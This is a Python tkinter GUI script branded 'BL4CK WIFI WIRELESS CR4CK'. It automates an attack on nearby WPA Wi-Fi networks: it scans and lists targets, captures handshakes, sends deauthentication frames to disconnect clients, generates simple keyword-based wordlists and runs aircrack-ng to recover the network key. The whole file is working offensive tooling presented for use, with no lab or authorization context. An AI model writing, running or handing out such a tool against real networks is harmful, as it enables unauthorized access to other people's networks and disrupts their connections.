
import tkinter as tk
from tkinter import filedialog, simpledialog, messagebox
import subprocess
import os
import threading
import tempfile
import time

class WifiCrackApp:
    def __init__(self, root):
        self.root = root
        self.root.title("BL4CK WIFI WIRELESS CR4CK")
        self.root.geometry("800x500")
        self.root.configure(bg="black")

        self.selected_network = None
        self.wordlist_path = None
        self.interface = "wlan0"

        self.show_intro()

    def clear_window(self):
        for widget in self.root.winfo_children():
            widget.destroy()

    def show_intro(self):
        self.clear_window()
        logo = tk.Label(self.root, text="BL4CK WIFI WIRELESS CR4CK", fg="lime", bg="black", font=("Courier", 22, "bold"))
        logo.pack(pady=50)

        crack_button = tk.Button(self.root, text="Crack WiFi", bg="blue", fg="yellow", font=("Courier", 18, "bold"),
                                 command=self.show_network_scan)
        crack_button.pack(pady=20)

    def show_network_scan(self):
        self.clear_window()
        label = tk.Label(self.root, text="Click to scan for nearby networks", bg="black", fg="white", font=("Courier", 14))
        label.pack(pady=10)

        scan_button = tk.Button(self.root, text="Scan Networks", bg="blue", fg="yellow", font=("Courier", 14),
                                command=self.scan_networks)
        scan_button.pack(pady=20)

    def scan_networks(self):
        self.clear_window()
        label = tk.Label(self.root, text="Scanning networks...", bg="black", fg="lime", font=("Courier", 14))
        label.pack(pady=10)

        subprocess.call(["airmon-ng", "start", self.interface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        airodump_output = tempfile.NamedTemporaryFile(delete=False)
        dump_cmd = ["airodump-ng", self.interface + "mon", "--write", airodump_output.name, "--output-format", "csv"]
        proc = subprocess.Popen(dump_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(10)
        proc.terminate()

        networks = []
        with open(airodump_output.name + "-01.csv", "r", errors='ignore') as f:
            lines = f.readlines()
            for line in lines:
                if line.count(",") > 10 and "Station" not in line:
                    parts = line.split(",")
                    bssid = parts[0].strip()
                    channel = parts[3].strip()
                    essid = parts[13].strip()
                    if essid:
                        networks.append((essid, bssid, channel))

        if not networks:
            tk.Label(self.root, text="No networks found!", bg="black", fg="red").pack()
            return

        tk.Label(self.root, text="Select a network to target:", bg="black", fg="white", font=("Courier", 14)).pack(pady=10)
        for essid, bssid, channel in networks:
            btn = tk.Button(self.root, text=essid, bg="gray20", fg="white", font=("Courier", 12),
                            command=lambda e=essid, b=bssid, c=channel: self.select_network(e, b, c))
            btn.pack(pady=3)

    def select_network(self, essid, bssid, channel):
        self.selected_network = (essid, bssid, channel)
        self.show_wordlist_options()

    def show_wordlist_options(self):
        self.clear_window()
        tk.Label(self.root, text=f"Target: {self.selected_network[0]}", bg="black", fg="white", font=("Courier", 14)).pack(pady=10)

        generate_btn = tk.Button(self.root, text="Generate Passwords", bg="blue", fg="yellow", font=("Courier", 14),
                                 command=self.generate_passwords)
        generate_btn.pack(pady=10)

        browse_btn = tk.Button(self.root, text="Browse Wordlist", bg="blue", fg="yellow", font=("Courier", 14),
                               command=self.browse_wordlist)
        browse_btn.pack(pady=10)

    def generate_passwords(self):
        keywords = simpledialog.askstring("Input", "Enter keywords (comma separated):")
        if not keywords:
            return
        use_symbols = messagebox.askyesno("Symbols", "Include symbols?")
        keywords = [k.strip() for k in keywords.split(",")]

        symbols = ['!', '@', '#'] if use_symbols else ['']
        passwords = []

        for word in keywords:
            for i in range(10, 100):
                for sym in symbols:
                    passwords.append(f"{word}{i}{sym}")

        self.wordlist_path = "/tmp/generated_wordlist.txt"
        with open(self.wordlist_path, "w") as f:
            for pwd in passwords:
                f.write(pwd + "\n")

        self.show_crack_button()

    def browse_wordlist(self):
        path = filedialog.askopenfilename(title="Select Wordlist")
        if path:
            self.wordlist_path = path
            self.show_crack_button()

    def show_crack_button(self):
        self.clear_window()
        crack_btn = tk.Button(self.root, text="CRACK", bg="red", fg="black", font=("Courier", 24, "bold"),
                              width=20, height=2, command=self.run_crack_process)
        crack_btn.pack(expand=True)

    def run_crack_process(self):
        self.clear_window()
        output = tk.Text(self.root, bg="black", fg="lime", font=("Courier", 12))
        output.pack(expand=True, fill=tk.BOTH)

        def log(msg, color="lime"):
            output.insert(tk.END, msg + "\n", color)
            output.tag_config(color, foreground=color)
            output.see(tk.END)

        def crack():
            essid, bssid, channel = self.selected_network
            iface = self.interface + "mon"

            log("Scanning for strongest Wi-Fi...")
            subprocess.call(["iwconfig", iface, "channel", channel])

            log("Capturing Handshake...")
            capture_file = "/tmp/handshake"
            dump_cmd = ["airodump-ng", "-c", channel, "--bssid", bssid, "-w", capture_file, iface]
            proc = subprocess.Popen(dump_cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(10)
            subprocess.call(["aireplay-ng", "--deauth", "10", "-a", bssid, iface], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(10)
            proc.terminate()

            log("Trying passwords...")
            crack_cmd = ["aircrack-ng", "-w", self.wordlist_path, "-b", bssid, capture_file + "-01.cap"]
            result = subprocess.run(crack_cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
            for line in result.stdout.splitlines():
                log(line)
                if "KEY FOUND!" in line:
                    log(f"🔑 Result: {line}", "red")
                    return

            log("Password not found in wordlist.", "red")

        threading.Thread(target=crack).start()

if __name__ == "__main__":
    root = tk.Tk()
    app = WifiCrackApp(root)
    root.mainloop()
